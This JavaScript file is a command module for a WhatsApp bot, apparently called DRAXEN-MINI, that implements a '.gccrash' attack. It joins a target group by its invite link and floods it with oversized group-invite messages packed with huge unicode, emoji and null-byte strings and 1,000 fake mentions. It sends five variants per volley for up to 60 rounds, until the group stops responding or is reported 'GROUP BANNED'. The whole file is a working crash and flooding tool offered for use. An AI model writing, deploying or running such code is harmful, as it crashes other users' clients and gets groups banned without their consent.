const { cmd } = require("../command");

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// ─── Owner check ─────────────────────────────────────────────────────────────
function checkOwner(conn, m) {
    const botNumber = String(conn?.user?.id || "").split(":")[0].replace(/\D/g, "");
    const senderNumber = String(m?.sender || m?.key?.participant || "").split(":")[0].replace(/\D/g, "");
    if (botNumber && senderNumber && botNumber === senderNumber) return true;
    try {
        const config = require("../config");
        const owners = [].concat(
            config?.owner || [], config?.owners || [],
            global?.owner || [], global?.owners || []
        ).map((n) => String(n).replace(/\D/g, ""));
        if (owners.includes(senderNumber)) return true;
    } catch {}
    return false;
}

// ─── Resolve invite link → JID ───────────────────────────────────────────────
async function resolveJid(conn, raw) {
    raw = String(raw || "").trim();
    if (raw.endsWith("@g.us")) return raw;
    let code = "";
    if (raw.includes("chat.whatsapp.com/")) {
        code = raw.split("chat.whatsapp.com/")[1]?.split("?")[0] || "";
    } else {
        code = raw.replace(/^https?:\/\//i, "").split("?")[0].trim();
    }
    if (!code) return null;
    try {
        const r = await conn.groupAcceptInvite(code);
        const jid = String(r ?? "").trim();
        return jid.endsWith("@g.us") ? jid : null;
    } catch { return null; }
}

// ─── Check if group is dead ──────────────────────────────────────────────────
async function isDead(conn, jid) {
    try {
        const meta = await conn.groupMetadata(jid);
        return !meta?.participants?.length;
    } catch (e) {
        const m = String(e?.message || "").toLowerCase();
        const c = e?.output?.statusCode ?? e?.data?.output?.statusCode;
        return (
            c === 401 || c === 403 || c === 404 ||
            m.includes("forbidden") || m.includes("not-authorized") ||
            m.includes("item-not-found") || m.includes("gone") ||
            m.includes("not found") || m.includes("not a participant")
        );
    }
}

// ─── Progress bar ────────────────────────────────────────────────────────────
function bar(done, total) {
    const pct = Math.round((done / total) * 100);
    const f = Math.round(pct / 10);
    return `${pct}% ${"█".repeat(f)}${"░".repeat(10 - f)}`;
}

// ─── Xgc — original group invite message overflow ────────────────────────────
async function Xgc(sock, target) {
    try {
        const LoveString = "ཹ".repeat(65000);
        const payload = LoveString.repeat(2);

        const message = {
            groupInviteMessage: {
                groupName: payload,
                groupJid: "561611-1627579259@g.us",
                inviteCode: "h+64P9RhJDzgXSPf",
                inviteExpiration: 32503680000,
                caption: "",
                thumbnail: null,
                contextInfo: {}
            }
        };

        await sock.relayMessage(target, message, {});
    } catch (error) {
        console.error("gcandroid failed →", error.message || error);
    }
}

// ─── Xgc variants — 5 payload variations for max pressure ────────────────────
const XGC_VARIANTS = [
    // 1. Original — weird unicode char, doubled
    async (sock, target) => {
        const payload = "ཹ".repeat(65000).repeat(2);
        await sock.relayMessage(target, {
            groupInviteMessage: {
                groupName: payload,
                groupJid: "561611-1627579259@g.us",
                inviteCode: "h+64P9RhJDzgXSPf",
                inviteExpiration: 32503680000,
                caption: "",
                thumbnail: null,
                contextInfo: {}
            }
        }, {}).catch(() => {});
    },

    // 2. Skull emoji variant — different JID + code
    async (sock, target) => {
        const payload = "💀".repeat(65000).repeat(2);
        await sock.relayMessage(target, {
            groupInviteMessage: {
                groupName: payload,
                groupJid: "561611-9876543210@g.us",
                inviteCode: "Xx9PqRsTuVwYzAbC",
                inviteExpiration: 32503680000,
                caption: "💀".repeat(5000),
                thumbnail: null,
                contextInfo: {}
            }
        }, {}).catch(() => {});
    },

    // 3. Mixed unicode — alternating chars
    async (sock, target) => {
        const payload = ("ཹ💀🔥".repeat(16250)).repeat(2);
        await sock.relayMessage(target, {
            groupInviteMessage: {
                groupName: payload,
                groupJid: "562222-1111111111@g.us",
                inviteCode: "Zz1Aa2Bb3Cc4Dd5E",
                inviteExpiration: 9999999999,
                caption: "",
                thumbnail: null,
                contextInfo: {}
            }
        }, {}).catch(() => {});
    },

    // 4. Max length — unicode + null bytes
    async (sock, target) => {
        const payload = "ཹ".repeat(65000) + "\u0000".repeat(65000);
        await sock.relayMessage(target, {
            groupInviteMessage: {
                groupName: payload,
                groupJid: "563333-2222222222@g.us",
                inviteCode: "AaAaAaAaAaAaAaAa",
                inviteExpiration: 32503680000,
                caption: "😈".repeat(5000),
                thumbnail: null,
                contextInfo: {}
            }
        }, {}).catch(() => {});
    },

    // 5. Huge contextInfo — mentions + quoted
    async (sock, target) => {
        const payload = "ཹ".repeat(65000).repeat(2);
        await sock.relayMessage(target, {
            groupInviteMessage: {
                groupName: payload,
                groupJid: "564444-3333333333@g.us",
                inviteCode: "BbBbBbBbBbBbBbBb",
                inviteExpiration: 32503680000,
                caption: "",
                thumbnail: null,
                contextInfo: {
                    mentionedJid: Array.from({ length: 1000 }, (_, i) => `${10000000000 + i}@s.whatsapp.net`),
                    quotedMessage: { conversation: "💀".repeat(10000) }
                }
            }
        }, {}).catch(() => {});
    }
];

// ─── Fire one volley — all 5 variants concurrently ───────────────────────────
async function fireVolley(sock, target) {
    await Promise.allSettled(XGC_VARIANTS.map((v) => v(sock, target)));
}

// ═════════════════════════════════════════════════════════════════════════════
// COMMAND — .gccrash  (Xgc group invite overflow)
// ═════════════════════════════════════════════════════════════════════════════
cmd({
    pattern: "gccrash",
    alias: ["crashgc", "xgc", "xgccrash", "invitecrash"],
    use: ".gccrash2 <group_link or JID>",
    desc: "Group invite overflow crash — huge groupName payload.",
    category: "owner",
    react: "💀",
    filename: __filename
}, async (conn, mek, m, { from, q, reply }) => {
    try {
        if (!checkOwner(conn, m)) return reply("❌ Owner only command.");
        if (!q) return reply("💀 Group link ya JID do!\nExample: .gccrash https://chat.whatsapp.com/XXXXX");

        const target = await resolveJid(conn, q);
        if (!target) return reply("❌ Invalid group link ya JID.");

        const ROUNDS = 60;
        const VOLLEYS_PER_ROUND = 3;
        const ROUND_DELAY = 80;

        let round = 0, dead = false;

        const initMsg = await conn.sendMessage(from, {
            text: `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮\n\n` +
                  `💀 *XGC CRASH INITIATED*\n\n` +
                  `🎯 Target: ${target}\n` +
                  `⚡ Vector: groupInviteMessage overflow\n` +
                  `🔄 Rounds: ${ROUNDS}\n` +
                  `📦 Payloads/volley: 5\n\n` +
                  `⏳ Starting...`
        }, { quoted: mek });

        while (!dead && round < ROUNDS) {
            round++;

            // Multiple volleys per round
            for (let v = 0; v < VOLLEYS_PER_ROUND; v++) {
                await fireVolley(conn, target);
                await sleep(30);
            }

            dead = await isDead(conn, target);

            if (initMsg?.key && round % 3 === 0) {
                await conn.sendMessage(from, {
                    text: `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮\n\n` +
                          `💀 *XGC CRASH — ROUND ${round}/${ROUNDS}*\n\n` +
                          `🎯 Target: ${target}\n` +
                          `💣 Volleys: ${round * VOLLEYS_PER_ROUND}\n` +
                          `📊 Progress: ${bar(round, ROUNDS)}\n` +
                          `📌 Status: ${dead ? "✅ Group Dead" : "⏳ Running..."}\n\n` +
                          `© POWERED BY ᴅʀᴀxᴇɴ-ᴍɪɴɪ`,
                    edit: initMsg.key
                }).catch(() => {});
            }

            if (!dead) await sleep(ROUND_DELAY);
        }

        const finalText =
            `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮\n\n` +
            (dead ? `✅ *GROUP BANNED*` : `⚠️ *MAX ROUNDS REACHED*`) + `\n\n` +
            `🎯 *Target:* ${target}\n` +
            `🔄 *Rounds:* ${round}\n` +
            `💣 *Total Volleys:* ${round * VOLLEYS_PER_ROUND}\n` +
            `⚡ *Total Payloads:* ${round * VOLLEYS_PER_ROUND * 5}\n\n` +
            `© POWERED BY ᴅʀᴀxᴇɴ-ᴍɪɴɪ`;

        if (initMsg?.key) {
            await conn.sendMessage(from, { text: finalText, edit: initMsg.key }).catch(() => {});
        } else {
            reply(finalText);
        }

        await conn.sendMessage(from, {
            react: { text: dead ? '✅' : '💀', key: mek.key }
        }).catch(() => {});
    } catch (e) {
        console.error("DRAXEN GCCRASH ERROR:", e.message);
        reply(`❌ Error: ${e.message}`);
    }
});

module.exports = { Xgc, XGC_VARIANTS, fireVolley };
